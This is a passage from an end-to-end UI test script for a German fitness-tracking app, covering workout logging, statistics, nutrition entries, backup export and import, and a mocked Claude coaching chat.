  }, planAId);
  assert.equal(st.active, planAId, 'Plan ist nicht aktiv');
  assert.equal(st.name, PLAN_A.name);
  assert.equal(st.source, 'claude');
  assert.equal(st.days.length, 4);
  assert.deepEqual(st.days.map((d) => d.name), PLAN_A.days.map((d) => d.name));
  assert.equal(st.custom.length, 1);
  assert.equal(st.custom[0].name, 'Cable Y-Raise');
  assert.equal(st.custom[0].muscle, 'schultern');
  assert.deepEqual(st.days[0].ids, ['bankdruecken', 'rudern_lh', 'schraegbank_kh', 'latzug', 'seitheben', st.custom[0].id]);
  assert.deepEqual(st.days[2].ids, ['schulterdruecken_kh', 'klimmzuege', 'kabelrudern', 'butterfly', 'curls_sz', 'trizepsdruecken_kabel']);
  assert.deepEqual(st.days[3].ids, ['kreuzheben', 'bulgarian_split', 'beinstrecker', 'hip_thrust', 'beinheben_haengend']);
  await page.locator('.pl-badge-live', { hasText: 'Aktiver Plan' }).waitFor();
  await shot('plan-detail-claude');
});

// ---------------------------------------------------------------------------------------------------------------
// 3. Training
// ---------------------------------------------------------------------------------------------------------------
const card = (i) => page.locator('.tr-wo .card.tr-ex').nth(i);
const setRow = (c, i) => c.locator('.tr-set').nth(i);
const restPanel = page.locator('.tr-rest');

await step('Training: nächstes Training vom Start aus beginnen', async () => {
  await tab('training').click();
  await expectHash(/^#\/training$/);
  await page.locator('.tr-hero .tr-kicker-text', { hasText: 'Nächstes Training' }).waitFor();
  assert.equal((await page.locator('.tr-hero .tr-hero-title').textContent()).trim(), 'Oberkörper A');
  assert.match(await page.locator('.tr-hero .tr-hero-plan').textContent(), /Ober\/Unter/);
  await shot('training-home');
  await page.locator('.tr-hero-btn', { hasText: 'Training starten' }).click();
  await expectHash(/^#\/training\/workout$/);
  await card(5).waitFor();
  assert.equal(await page.locator('.tr-wo .card.tr-ex').count(), 6);
  assert.equal(await setRow(card(0), 2).count(), 1);
  assert.equal(await card(0).locator('.tr-set').count(), 3, 'Bankdrücken sollte 3 Sätze haben');
  const aw = await db((store) => store.getMeta('activeWorkout'));
  assert.ok(aw, 'activeWorkout fehlt');
  assert.equal(aw.planId, planAId);
  assert.equal(aw.name, 'Oberkörper A');
  assert.equal(aw.exercises[0].exerciseId, 'bankdruecken');
});

await step('Training: Sätze eintragen, abhaken, Pausentimer', async () => {
  const c0 = card(0);
  const s1 = setRow(c0, 0);
  await s1.locator('.tr-in-kg').fill('60');
  await s1.locator('.tr-in-reps').fill('8');
  await s1.locator('.tr-check').click();
  await page.locator('.tr-wo .card.tr-ex').first().locator('.tr-set').first().and(page.locator('.tr-set.done')).waitFor();
  // Pausentimer erscheint
  await page.locator('.tr-rest.show').waitFor();
  assert.match(await page.locator('.tr-rest-label').textContent(), /Pause · Bankdrücken/);
  let rt = await db((store) => store.getMeta('restTimer'));
  assert.equal(rt.total, 150, 'Pause aus dem Plan (150 s) erwartet');
  // Werte werden in den nächsten Satz übernommen
  const s2 = setRow(card(0), 1);
  assert.equal(await s2.locator('.tr-in-kg').inputValue(), '60');
  assert.equal(await s2.locator('.tr-in-reps').inputValue(), '8');
  await shot('workout-rest-timer');
  await page.locator('.tr-rest-btn', { hasText: '+15 s' }).click();
  await waitDb((store) => (store.getMeta('restTimer') || {}).total === 165, null, 'Pause +15 s');
  await page.locator('.tr-rest-skip').click();
  await page.locator('.tr-rest.show').waitFor({ state: 'detached' }).catch(() => {});
  await page.waitForFunction(() => !document.querySelector('.tr-rest.show'));
  rt = await db((store) => store.getMeta('restTimer'));
  assert.equal(rt, null, 'Pausentimer sollte gestoppt sein');

  // Satz 2: Wiederholungen ändern und abhaken
  await setRow(card(0), 1).locator('.tr-in-reps').fill('7');
  await setRow(card(0), 1).locator('.tr-check').click();
  await page.locator('.tr-rest.show').waitFor();
  await page.locator('.tr-rest-skip').click();
  await page.waitForFunction(() => !document.querySelector('.tr-rest.show'));
  // Satz 3 abhaken: Gewicht übernommen, Wiederholungen = Planziel (8) → Pause läuft weiter, während neu geladen wird
  const s3 = setRow(card(0), 2);
  assert.equal(await s3.locator('.tr-in-kg').inputValue(), '60');
  assert.equal(await s3.locator('.tr-in-reps').inputValue(), '8');
  await s3.locator('.tr-check').click();
  await page.locator('.tr-rest.show').waitFor();
  await waitDb((store) => {
    const aw = store.getMeta('activeWorkout');
    return aw && aw.exercises[0].sets.filter((s) => s.done).length === 3;
  }, null, '3 abgehakte Sätze');
});

let awBeforeReload;
await step('Training: Neu laden mitten im Training – nichts geht verloren', async () => {
  await flushDb();
  awBeforeReload = await db((store) => ({ aw: store.getMeta('activeWorkout'), rt: store.getMeta('restTimer') }));
  assert.ok(awBeforeReload.rt && awBeforeReload.rt.endAt > Date.now(), 'Pause sollte noch laufen');
  await page.reload();
  await expectHash(/^#\/training\/workout$/);
  await card(5).waitFor();
  const after = await db((store) => ({ aw: store.getMeta('activeWorkout'), rt: store.getMeta('restTimer') }));
  assert.deepEqual(after.aw, awBeforeReload.aw, 'activeWorkout nach dem Neuladen verändert');
  assert.deepEqual(after.rt, awBeforeReload.rt, 'Pausentimer nach dem Neuladen verändert');
  const rows = card(0).locator('.tr-set');
  assert.equal(await rows.count(), 3);
  for (let i = 0; i < 3; i++) {
    assert.match(await rows.nth(i).getAttribute('class'), /\bdone\b/, `Satz ${i + 1} nicht mehr abgehakt`);
    assert.equal(await rows.nth(i).locator('.tr-in-kg').inputValue(), '60');
  }
  assert.equal(await rows.nth(0).locator('.tr-in-reps').inputValue(), '8');
  assert.equal(await rows.nth(1).locator('.tr-in-reps').inputValue(), '7');
  assert.equal(await rows.nth(2).locator('.tr-in-reps').inputValue(), '8');
  // laufende Pause wird nach dem Neuladen wieder angezeigt
  await page.locator('.tr-rest.show').waitFor();
  await shot('workout-after-reload');
  await page.locator('.tr-rest-skip').click();
  await page.waitForFunction(() => !document.querySelector('.tr-rest.show'));
});

await step('Training: Übung über die Auswahl hinzufügen', async () => {
  await page.locator('.tr-add-ex').click();
  const picker = page.locator('.sheet-wrap.open .sheet');
  await picker.locator('.search-field input').fill('Hammer');
  await picker.locator('.picker-row', { hasText: 'Hammercurls' }).click();
  await picker.getByRole('button', { name: '1 Übung hinzufügen' }).click();
  await expectNoOpenSheet();
  await card(6).waitFor();
  assert.equal(await page.locator('.tr-wo .card.tr-ex').count(), 7);
  assert.match(await card(6).textContent(), /Hammercurls/);
  const c6 = card(6);
  assert.ok(await c6.locator('.tr-set').count() >= 1, 'neue Übung hat keine Sätze');
  await setRow(c6, 0).locator('.tr-in-kg').fill('14');
  await setRow(c6, 0).locator('.tr-in-reps').fill('12');
  // Doppeltipp auf ✓ darf den Satz nicht gleich wieder entabhaken
  await setRow(c6, 0).locator('.tr-check').dblclick();
  await page.locator('.tr-rest.show').waitFor();
  const rt = await db((store) => store.getMeta('restTimer'));
  assert.equal(rt.total, 90, 'Standard-Pause (90 s) für hinzugefügte Übung erwartet');
  assert.match(await setRow(card(6), 0).getAttribute('class'), /\bdone\b/, 'Satz nach Doppeltipp nicht mehr abgehakt');
  await page.locator('.tr-rest-skip').click();
  await page.waitForFunction(() => !document.querySelector('.tr-rest.show'));
  await shot('workout-added-exercise');
});

let workoutId;
await step('Training beenden → Zusammenfassung → Verlauf', async () => {
  await page.locator('.tr-bar-finish').click();
  const dlg = dialog('Training beenden?');
  await dlg.waitFor();
  assert.match(await dlg.textContent(), /nicht abgehakt/);
  await dlg.getByRole('button', { name: 'Beenden' }).click();
  const sum = page.locator('.sheet-wrap.open .tr-sum-sheet');
  await sum.waitFor();
  await sum.getByText('Stark gemacht, Max!').waitFor();
  await expectHash(/^#\/training$/);
  const st = await db((store) => ({
    aw: store.getMeta('activeWorkout'), rt: store.getMeta('restTimer'),
    ws: store.all('workouts').map((w) => ({ id: w.id, name: w.name, endedAt: w.endedAt, planId: w.planId, ex: w.exercises.map((e) => ({ id: e.exerciseId, sets: e.sets.map((s) => [s.weight, s.reps, s.done]) })) })),
  }));
  assert.equal(st.aw, null, 'activeWorkout nach dem Beenden nicht gelöscht');
  assert.equal(st.ws.length, 1);
  const w = st.ws[0];
  workoutId = w.id;
  assert.ok(w.endedAt > 0);
  assert.equal(w.planId, planAId);
  assert.deepEqual(w.ex, [
    { id: 'bankdruecken', sets: [[60, 8, true], [60, 7, true], [60, 8, true]] },
    { id: 'hammercurls', sets: [[14, 12, true]] },
  ]);
  await shot('workout-summary');
  await sum.getByRole('button', { name: 'Details' }).click();
  await expectHash(new RegExp(`^#/training/history/${encodeURIComponent(workoutId)}$`));
  await page.locator('.tr-dex-head').nth(1).waitFor();
  assert.equal(await page.locator('.tr-dex-head').count(), 2);
  assert.match(await page.locator('.tr-dex-head').nth(0).textContent(), /Bankdrücken \(Langhantel\)/);
  assert.match(await page.locator('.tr-dex-head').nth(1).textContent(), /Hammercurls/);
  await shot('history-detail');
});

// ---------------------------------------------------------------------------------------------------------------
// 4. Statistik
// ---------------------------------------------------------------------------------------------------------------
await step('Statistik: Übungsdetail zeigt das Training', async () => {
  await page.locator('.tr-dex-head').nth(0).click();
  await expectHash(/^#\/stats\/exercise\/bankdruecken$/);
  const kpi = page.locator('.st-kpi', { hasText: 'Schwerster Satz' });
  await kpi.waitFor();
  assert.match(await kpi.textContent(), /60/);
  assert.match(await page.locator('.st-kpi', { hasText: 'Trainings' }).textContent(), /1/);
  await page.getByText('Dein erster Eintrag ist gespeichert').waitFor();
  await shot('stats-exercise');
});

await step('Statistik-Übersicht zeigt das Training', async () => {
  await tab('stats').click();
  await expectHash(/^#\/stats$/);
  const rec = page.locator('.st-rec-row', { hasText: 'Bankdrücken (Langhantel)' }).first();
  await rec.waitFor();
  await page.locator('.st-bw').first().waitFor();
  const text = await page.locator('#app, main, body').first().textContent();
  assert.match(text, /Hammercurls/);
  await shot('stats-overview');
});

await step('Körpergewicht eintragen', async () => {
  await page.locator('.st-bw-add').first().click();
  const dlg = dialog('Gewicht eintragen');
  await dlg.waitFor();
  const kg = dlg.getByLabel('Gewicht in kg', { exact: true });
  assert.equal(await kg.inputValue(), '82,5', 'Vorbelegung mit letztem Gewicht erwartet');
  await kg.fill('83,1');
  await dlg.locator('.st-date-input').fill(todayKey(-1));
  await dlg.getByText(/Letzter Eintrag: 82,5 kg/).waitFor();
  await dlg.getByRole('button', { name: 'Speichern' }).click();
  await expectNoOpenSheet();
  await toastWith('Gewicht gespeichert').waitFor();
  const st = await db((store) => ({ bw: store.all('bodyweight').map((b) => [b.date, b.kg]).sort(), w: store.profile().weightKg }));
  assert.deepEqual(st.bw, [[todayKey(-1), 83.1], [todayKey(), 82.5]]);
  assert.equal(st.w, 82.5, 'Profilgewicht = neuester Eintrag');
  // Ab zwei Einträgen: Diagramm
  await page.locator('.st-bw svg').first().waitFor();
  await page.locator('.st-bw').first().scrollIntoViewIfNeeded();
  await shot('stats-bodyweight');
});

// ---------------------------------------------------------------------------------------------------------------
// 5. Ernährung
// ---------------------------------------------------------------------------------------------------------------
await step('Ernährung: Lebensmittel suchen, Portion wählen, hinzufügen', async () => {
  await tab('nutrition').click();
  await expectHash(/^#\/nutrition$/);
  await page.locator('[data-meal="fruehstueck"] .nu-add-btn').click();
  const sh = page.locator('.sheet-wrap.open .nu-add-sheet');
  await sh.waitFor();
  await sh.locator('.nu-search-input').fill('Banane');
  await sh.locator('.nu-food', { hasText: 'Banane' }).first().click();
  await sh.locator('.nu-amount').waitFor();
  await sh.locator('.nu-portion-chips .chip', { hasText: '1 Stück (120 g)' }).click();
  await sh.getByRole('button', { name: 'Hinzufügen · 112 kcal' }).waitFor();
  await shot('nutrition-amount');
  await sh.getByRole('button', { name: 'Hinzufügen · 112 kcal' }).click();
  await sh.locator('.nu-done-btn').waitFor();
});

await step('Ernährung: Schnelleintrag', async () => {
  const sh = page.locator('.sheet-wrap.open .nu-add-sheet');
  await sh.locator('.nu-tool', { hasText: /Schnell/ }).click();
  const q = dialog('Schnelleintrag');
  await q.waitFor();
  await q.locator('.field', { hasText: 'Bezeichnung' }).locator('input').fill('Kantinenessen');
  await q.getByLabel('Kalorien', { exact: true }).fill('650');
  await q.getByLabel('Eiweiß', { exact: true }).fill('35');
  await q.getByRole('button', { name: 'Eintragen' }).click();
  await q.waitFor({ state: 'detached' });
  await sh.locator('.nu-done-info', { hasText: '2 Einträge' }).waitFor();
  await sh.locator('.nu-done-btn').click();
  await expectNoOpenSheet();
  const log = await db((store) => store.all('foodLog').map((e) => ({ name: e.name, meal: e.meal, kcal: e.kcal, date: e.date, portion: e.portion || null, quick: !!e.quick, protein: e.protein })));
  log.sort((a, b) => a.name.localeCompare(b.name));
  assert.ok(Math.abs(log[0].protein - 1.3) < 0.11, 'Eiweiß der Banane: ' + log[0].protein);
  assert.deepEqual(log.map(({ protein, ...x }) => x), [
    { name: 'Banane', meal: 'fruehstueck', kcal: 112, date: todayKey(), portion: { label: 'Stück', amount: 120, count: 1 }, quick: false },
    { name: 'Kantinenessen', meal: 'fruehstueck', kcal: 650, date: todayKey(), portion: null, quick: true },
  ]);
  assert.equal(log[1].protein, 35);
  assert.equal(await page.locator('.nu-entry').count(), 2);
  await shot('nutrition-two-entries');
});

await step('Ernährung: Eintrag löschen', async () => {
  await page.locator('.nu-entry', { hasText: 'Kantinenessen' }).click();
  const edit = page.locator('.sheet-wrap.open .sheet').last();
  await edit.getByRole('button', { name: 'Eintrag löschen' }).click();
  const conf = dialog('Eintrag löschen?');
  await conf.waitFor();
  await conf.getByRole('button', { name: 'Löschen' }).click();
  await expectNoOpenSheet();
  await page.waitForFunction(() => document.querySelectorAll('.nu-entry').length === 1);
  const log = await db((store) => store.all('foodLog').map((e) => e.name));
  assert.deepEqual(log, ['Banane']);
  await shot('nutrition-after-delete');
});

// ---------------------------------------------------------------------------------------------------------------
// 6. Profil: Einstellung, Sicherung, Löschen, Import
// ---------------------------------------------------------------------------------------------------------------
await step('Profil: Einstellung ändern (Standard-Pause)', async () => {
  await tab('profile').click();
  await expectHash(/^#\/profile$/);
  await page.locator('.list-row', { hasText: 'Standard-Pause' }).click();
  const g = dialog('Standard-Pause');
  await g.waitFor();
  await g.locator('.pr-grid-item', { hasText: '2:00' }).click();
  await expectNoOpenSheet();
  await waitDb((store) => store.settings().defaultRest === 120, null, 'defaultRest = 120');
  await page.locator('.list-row', { hasText: 'Standard-Pause' }).filter({ hasText: '2:00 Min.' }).waitFor();
  // Schalter
  const sw = page.locator('.list-row', { hasText: 'Ton am Pausenende' }).locator('input[type="checkbox"]');
  const before = await sw.isChecked();
  await page.locator('.list-row', { hasText: 'Ton am Pausenende' }).locator('.switch').click();
  await waitDb((store, b) => store.settings().sound === !b, before, 'sound umgeschaltet');
  await shot('profile-settings');
});

let backupText;
await step('Profil: Sicherung exportieren (Teilen-Menü)', async () => {
  await page.locator('.pr-export').click();
  await page.waitForFunction(() => !!window.__shared);
  const shared = await page.evaluate(() => window.__shared);
  assert.match(shared.name, /^KraftLog-Sicherung-\d{4}-\d{2}-\d{2}\.json$/);
  backupText = shared.text;
  fs.writeFileSync(path.join(OUT, shared.name), backupText);
  const data = JSON.parse(backupText);
  assert.equal(data.app, 'KraftLog');
  assert.equal(data.collections.workouts.length, 1);
  assert.equal(data.collections.plans.length, 1);
  assert.equal(data.collections.foodLog.length, 1);
  assert.equal(data.collections.bodyweight.length, 2);
  assert.equal(data.collections.exercises.length, 1);
  assert.equal(data.meta.profile.name, 'Max');
  assert.equal(data.meta.settings.defaultRest, 120);
  assert.equal(data.meta.activePlanId, planAId);
  assert.ok(!('apiKey' in data.meta.settings), 'API-Schlüssel darf nicht exportiert werden');
  await toastWith('Sicherung erstellt').waitFor();
  await waitDb((store) => store.getMeta('lastBackupAt') > 0, null, 'lastBackupAt');
});

await step('Profil: Alle Daten löschen', async () => {
  await page.locator('.pr-clear-row').click();
  const dlg = dialog('Alle Daten löschen?');
  await dlg.waitFor();
  const btn = dlg.locator('.pr-clear-confirm');
  assert.equal(await btn.isDisabled(), true);
  await dlg.locator('.pr-clear-input').fill('löschen');
  assert.equal(await btn.isDisabled(), false);
  await shot('profile-clear');
  await Promise.all([page.waitForEvent('load'), btn.click()]);
  await expectHash(/^#\/welcome$/);
  await page.locator('.pr-brand').waitFor();
  const st = await db((store) => ({
    n: ['workouts', 'plans', 'foodLog', 'foods', 'bodyweight', 'exercises'].reduce((s, c) => s + store.all(c).length, 0),
    onboarded: store.getMeta('onboarded'), profile: store.getMeta('profile'),
  }));
  assert.deepEqual(st, { n: 0, onboarded: null, profile: null });
  await toastWith('Alle Daten wurden gelöscht').waitFor();
  await shot('after-clear-welcome');
});

await step('Sicherung importieren (vom Willkommen-Bildschirm) → Daten sind zurück', async () => {
  const [chooser] = await Promise.all([
    page.waitForEvent('filechooser'),
    page.getByRole('button', { name: 'Sicherung wiederherstellen' }).click(),
  ]);
  await chooser.setFiles({ name: `KraftLog-Sicherung-${todayKey()}.json`, mimeType: 'application/json', buffer: Buffer.from(backupText) });
  const dlg = dialog('Sicherung importieren?');
  await dlg.waitFor();
  const stats = await dlg.locator('.pr-import-stat').allTextContents();
  assert.deepEqual(stats.map((s) => s.replace(/\s+/g, ' ').trim()), ['1Trainings', '1Pläne', '1Mahlzeiten', '2Gewichte']);
  assert.match(await dlg.textContent(), /Profil: Max/);
  await shot('import-confirm');
  await Promise.all([page.waitForEvent('load'), dlg.locator('.pr-import-confirm').click()]);
  await expectHash(/^#\/profile$/);
  await toastWith('Sicherung importiert – 1 Training wiederhergestellt').waitFor();
  const st = await db((store, id) => ({
    workouts: store.all('workouts').map((w) => w.id), plans: store.all('plans').length, active: store.getMeta('activePlanId'),
    food: store.all('foodLog').map((e) => e.name), bw: store.all('bodyweight').length, custom: store.all('exercises').map((e) => e.name),
    name: store.profile().name, rest: store.settings().defaultRest, onboarded: store.getMeta('onboarded'),
    plan: store.get('plans', id) && store.get('plans', id).name,
  }), planAId);
  assert.deepEqual(st, {
    workouts: [workoutId], plans: 1, active: planAId, food: ['Banane'], bw: 2, custom: ['Cable Y-Raise'],
    name: 'Max', rest: 120, onboarded: true, plan: PLAN_A.name,
  });
  await page.getByText('Max').first().waitFor();
  await shot('after-import-profile');
  // Beschädigte Sicherung direkt am Store: wird abgelehnt, bevor etwas gelöscht wird (kein halber Import)
  const bad = await db(async (store) => {
    let err = null;
    try { await store.importAll({ app: 'KraftLog', collections: { workouts: [], plans: { kaputt: true } }, meta: {} }); } catch (e) { err = e.message; }
    await store.flush();
    return { err, workouts: store.all('workouts').length, plans: store.all('plans').length, onboarded: store.getMeta('onboarded') };
  });
  assert.ok(bad.err, 'beschädigte Sicherung muss abgelehnt werden');
  assert.deepEqual([bad.workouts, bad.plans, bad.onboarded], [1, 1, true], 'beschädigte Sicherung hat Daten gelöscht');
  // Verlauf ist wieder da
  await tab('training').click();
  await page.locator('.tr-hero .tr-hero-title').waitFor();
  // nächster Tag nach dem abgeschlossenen „Oberkörper A“
  assert.equal((await page.locator('.tr-hero .tr-hero-title').textContent()).trim(), 'Unterkörper A');
});

await step('Speichern übersteht eine verlorene IndexedDB-Verbindung (iOS)', async () => {
  const r = await page.evaluate(async () => {
    const { store } = await import('/js/store.js');
    const orig = IDBDatabase.prototype.transaction;
    let thrown = 0;
    // Safari schließt die Verbindung im Hintergrund: der nächste Schreibversuch scheitert mit InvalidStateError
    IDBDatabase.prototype.transaction = function (...a) {
      if (a[1] === 'readwrite' && !thrown) { thrown++; throw new DOMException('The database connection is closing.', 'InvalidStateError'); }
      return orig.apply(this, a);
    };
    try {
      store.setMeta('e2eProbe', { v: 1 });
      store.setMeta('e2eProbe', { v: 42 });
      await store.flush();
    } finally { IDBDatabase.prototype.transaction = orig; }
    const fromDisk = await new Promise((res, rej) => {
      const rq = indexedDB.open('kraftlog');
      rq.onsuccess = () => {
        const d = rq.result;
        const g = d.transaction('meta').objectStore('meta').get('e2eProbe');
        g.onsuccess = () => { res(g.result ? g.result.value : null); d.close(); };
        g.onerror = () => rej(g.error);
      };
      rq.onerror = () => rej(rq.error);
    });
    store.setMeta('e2eProbe', null);
    await store.flush();
    return { thrown, fromDisk };
  });
  assert.equal(r.thrown, 1);
  assert.deepEqual(r.fromDisk, { v: 42 }, 'Wert nach Verbindungsverlust nicht (oder veraltet) gespeichert');
});

// ---------------------------------------------------------------------------------------------------------------
// 7. Claude-Trainer Modus B (API-Schlüssel, gemockte Messages API)
// ---------------------------------------------------------------------------------------------------------------
await step('Profil: API-Schlüssel speichern & testen', async () => {
  await tab('profile').click();
  await expectHash(/^#\/profile$/);
  await page.locator('.section-title', { hasText: 'Claude-Trainer' }).scrollIntoViewIfNeeded();
  await page.locator('.pr-key-input').fill(API_KEY);
  await page.locator('.pr-key-save').click();
  await page.getByText('Der Schlüssel funktioniert').first().waitFor();
  assert.equal(apiCalls.length, 1);
  const c = apiCalls[0];
  // Das mitgelieferte SDK sendet den Schlüssel je nach API-Version als x-api-key oder Authorization: Bearer.
  assert.ok(c.headers['x-api-key'] === API_KEY || c.headers.authorization === `Bearer ${API_KEY}`, 'API-Schlüssel fehlt in der Anfrage');
  assert.equal(c.headers['anthropic-dangerous-direct-browser-access'], 'true');
  assert.equal(new URL(c.url).origin + new URL(c.url).pathname, 'https://api.anthropic.com/v1/messages', 'Schlüssel nur an api.anthropic.com');
  assert.ok(!c.url.includes(API_KEY), 'API-Schlüssel in der URL');
  assert.equal(c.body.model, 'claude-opus-5-5');
  assert.match(c.headers['anthropic-beta'] || '', /server-side-fallback-2026-07-01/, 'Beta-Header für den serverseitigen Fallback fehlt');
  assert.equal(c.body.fallbacks, 'default');
  assert.equal(c.body.stream, true, 'Anfragen ohne Schema sollen gestreamt werden');
  const st = await db((store) => store.settings().apiKey);
  assert.equal(st, API_KEY);
  await shot('profile-key-ok');
});

await step('Claude-Trainer Modus B: Chat mit Rückfrage', async () => {
  await tab('plans').click();
  await expectHash(/^#\/plans$/);
  await page.locator('.pl-hero').first().click();
  await expectHash(/^#\/plans\/coach$/);
  await page.locator('.co-cta-chat', { hasText: 'Direkt hier mit Claude chatten' }).click();
  await expectHash(/^#\/plans\/coach\/chat$/);
  await page.locator('.co-msg.assistant .co-bubble', { hasText: 'Bevor ich loslege' }).waitFor();
  assert.equal(apiCalls.length, 2);
  const b = apiCalls[1].body;
  assert.equal(b.model, 'claude-opus-5-5');
  assert.ok(Array.isArray(b.tools) && b.tools.some((t) => t.name === 'propose_plan'), 'Werkzeug propose_plan fehlt');
  assert.equal(b.messages.length, 1);
  assert.equal(b.messages[0].role, 'user');
  assert.ok(!('budget_tokens' in (b.thinking || {})), 'budget_tokens wird von Opus 5.5 abgelehnt');
  assert.equal(b.stream, true, 'Chat soll gestreamt werden (lange Planantworten)');
  assert.equal(b.output_config && b.output_config.effort, 'medium');
  assert.ok(b.tools.every((t) => t.strict === true && !t.eager_input_streaming), 'strict-Werkzeug ohne eager_input_streaming erwartet');
  assert.notEqual((b.tool_choice || {}).type, 'tool', 'erzwungenes tool_choice wird von Opus 5.5 abgelehnt');
  await shot('chat-question');
});

let planBId;
let genPlanId;
await step('Claude-Trainer Modus B: Planvorschlag → übernehmen', async () => {
  await page.locator('.co-chat-input').fill('Nein, keine Beschwerden. Kabelzug ist da.');
  await page.locator('.co-send').click();
  const pc = page.locator('.co-plancard');
  await pc.waitFor();
  await pc.locator('.co-plancard-name', { hasText: PLAN_B.name }).waitFor();
  assert.equal(apiCalls.length, 3);
  const b = apiCalls[2].body;
  assert.deepEqual(b.messages.map((m) => m.role), ['user', 'assistant', 'user']);
  assert.deepEqual(b.messages[1].content, MSG_QUESTION.content, 'Antwort inkl. Thinking-Block muss unverändert zurückgehen');
  await shot('chat-plancard');
  await pc.getByRole('button', { name: /Plan übernehmen/ }).click();
  await pc.locator('.badge', { hasText: 'Übernommen' }).waitFor();
  const st = await db((store) => {
    const id = store.getMeta('activePlanId');
    const p = store.get('plans', id);
    const reps = {};
    for (const d of (p && p.days) || []) for (const e of d.exercises) reps[e.exerciseId] = [e.repsMin, e.repsMax];
    return { id, name: p && p.name, source: p && p.source, n: store.all('plans').length, reps };
  });
  assert.equal(st.name, PLAN_B.name);
  assert.equal(st.source, 'claude');
  assert.equal(st.n, 2);
  // Halteübungen: Sekunden – 120 s bleiben erhalten, „1 Wdh. + 20–30 Sekunden im Hinweis“ wird zu 20–30 s
  assert.deepEqual(st.reps.plank, [45, 120], 'Plank-Dauer in Sekunden erwartet');
  assert.deepEqual(st.reps.seitstuetz, [20, 30], 'Seitstütz-Dauer aus dem Hinweis erwartet');
  planBId = st.id;
  await shot('chat-adopted');
});

await step('Claude-Trainer Modus B: Folgeanfrage beginnt mit tool_result', async () => {
  await page.locator('.co-chat-input').fill('Kannst du noch Bizeps ergänzen?');
  await page.locator('.co-send').click();
  const fbBubble = page.locator('.co-msg.assistant .co-bubble', { hasText: 'Hammercurls' });
  await fbBubble.waitFor();
  // Text vor und nach dem Modellwechsel bildet eine Antwort; der abgebrochene Planvorschlag davor wird nicht angezeigt
  assert.equal((await fbBubble.textContent()).trim(), 'Klar! Bizeps ergänze ich am Oberkörper B mit 3 × 10–12 Hammercurls.');
  assert.equal(await page.locator('.co-plancard').count(), 1, 'Planvorschlag vor dem Modellwechsel darf nicht erscheinen');
  assert.equal(apiCalls.length, 4);
  const msgs = apiCalls[3].body.messages;
  assert.deepEqual(msgs.map((m) => m.role), ['user', 'assistant', 'user', 'assistant', 'user']);
  const last = msgs[msgs.length - 1];
  assert.ok(Array.isArray(last.content), 'letzte Nachricht sollte Blöcke enthalten');
  assert.equal(last.content[0].type, 'tool_result', 'Folgeanfrage muss mit tool_result beginnen');
  assert.equal(last.content[0].tool_use_id, 'toolu_e2e_1');
  assert.match(JSON.stringify(last.content[0].content), /übernommen/i);
  assert.ok(last.content.some((c) => c.type === 'text' && /Bizeps/.test(c.text)), 'Nutzertext fehlt');
  assert.deepEqual(msgs[3].content, MSG_PLAN.content, 'Assistent-Nachricht mit tool_use muss unverändert zurückgehen');
  await shot('chat-followup');
});

await step('Claude-Trainer Modus B: Verlauf nach Modellwechsel (fallback) korrekt zurückschicken', async () => {
  await page.locator('.co-chat-input').fill('Danke!');
  await page.locator('.co-send').click();
  await page.locator('.co-msg.assistant .co-bubble', { hasText: 'Viel Erfolg' }).waitFor();
  assert.equal(apiCalls.length, 5);
  const msgs = apiCalls[4].body.messages;
  assert.deepEqual(msgs.map((m) => m.role), ['user', 'assistant', 'user', 'assistant', 'user', 'assistant', 'user']);
  assert.deepEqual(msgs[1].content, MSG_QUESTION.content);
  assert.deepEqual(msgs[3].content, MSG_PLAN.content);
  // vor dem letzten fallback-Block: thinking und tool_use weglassen, Text und fallback-Block bleiben an ihrer Stelle
  assert.deepEqual(msgs[5].content, [
    { type: 'text', text: 'Klar! Bizeps ergänze ich am ' },
    FALLBACK_BLOCK,
    { type: 'thinking', thinking: '', signature: 'sig-e2e-CCC' },
    { type: 'text', text: '**Oberkörper B** mit 3 × 10–12 Hammercurls.' },
  ]);
  // kein tool_result für den abgebrochenen tool_use-Block
  assert.deepEqual(msgs[6].content, [{ type: 'text', text: 'Danke!' }]);
  // gespeicherter Verlauf bleibt vollständig (append-only)
  const stored = await db((store) => store.getMeta('coachChat').messages[5].content);
  assert.deepEqual(stored, MSG_FOLLOWUP.content);
  await shot('chat-fallback');
});

// ---------------------------------------------------------------------------------------------------------------
// 8. Plan-Assistent offline
// ---------------------------------------------------------------------------------------------------------------
await step('Plan-Assistent erstellt offline einen Plan', async () => {
  // Chat (ohne Tab-Leiste) → Zurück zum Fragebogen → Zurück zu den Plänen
  await page.locator('.co-chat-head .nav-back').click();
  await expectHash(/^#\/plans\/coach$/);
  await page.locator('.page-header .nav-back', { hasText: 'Pläne' }).click();
  await expectHash(/^#\/plans$/);
  await page.locator('.pl-active', { hasText: PLAN_B.name }).waitFor();
  await context.setOffline(true);
  await page.locator('.pl-create-tile', { hasText: 'Plan-Assistent' }).click();
  await expectHash(/^#\/plans\/generator$/);
  const bar = page.locator('.pl-bar .btn');
  for (let i = 0; i < 10; i++) {
    await bar.waitFor();
    const label = (await bar.textContent()).trim();
    if (label === 'Plan speichern') break;
    assert.ok(['Weiter', 'Plan erstellen'].includes(label), 'unerwarteter Knopf: ' + label);
    // Antworten sind aus dem Profil vorbelegt
    assert.equal(await bar.isDisabled(), false, 'Frage nicht vorbelegt');
    if (i === 0) await shot('generator-question');
    const title = await page.locator('.pl-wiz-title').textContent();
    await bar.click();
    if (label === 'Weiter') await page.waitForFunction((t) => document.querySelector('.pl-wiz-title')?.textContent !== t, title);
  }
  await page.getByText('Das ist dein Plan').waitFor();
  await shot('generator-preview');
  await page.locator('.pl-bar .btn', { hasText: 'Plan speichern' }).click();
  const hash = await expectHash(/^#\/plans\/[^/]+$/);
  const id = decodeURIComponent(hash.split('/')[2]);
  const st = await db(async (store, pid) => {
    const { getExercise } = await import('/js/data/exercises.js');
    const p = store.get('plans', pid);
    return {
      active: store.getMeta('activePlanId'), source: p.source, days: p.days.length,
      exCounts: p.days.map((d) => d.exercises.length),
      missing: p.days.flatMap((d) => d.exercises.filter((e) => getExercise(e.exerciseId).missing).map((e) => e.exerciseId)),
      plans: store.all('plans').length,
    };
  }, id);
  assert.equal(st.source, 'assistent');
  assert.equal(st.active, id, 'erzeugter Plan sollte aktiv sein');
  assert.equal(st.days, 4, '4 Trainingstage laut Profil');
  assert.ok(st.exCounts.every((n) => n >= 4 && n <= 6), 'Übungen pro Tag (60 Min.): ' + st.exCounts);
  assert.deepEqual(st.missing, []);
  assert.equal(st.plans, 3);
  assert.notEqual(id, planBId);
  await page.locator('.pl-badge-live', { hasText: 'Aktiver Plan' }).waitFor();
  genPlanId = id;
  await shot('generator-plan');
  await context.setOffline(false);
});

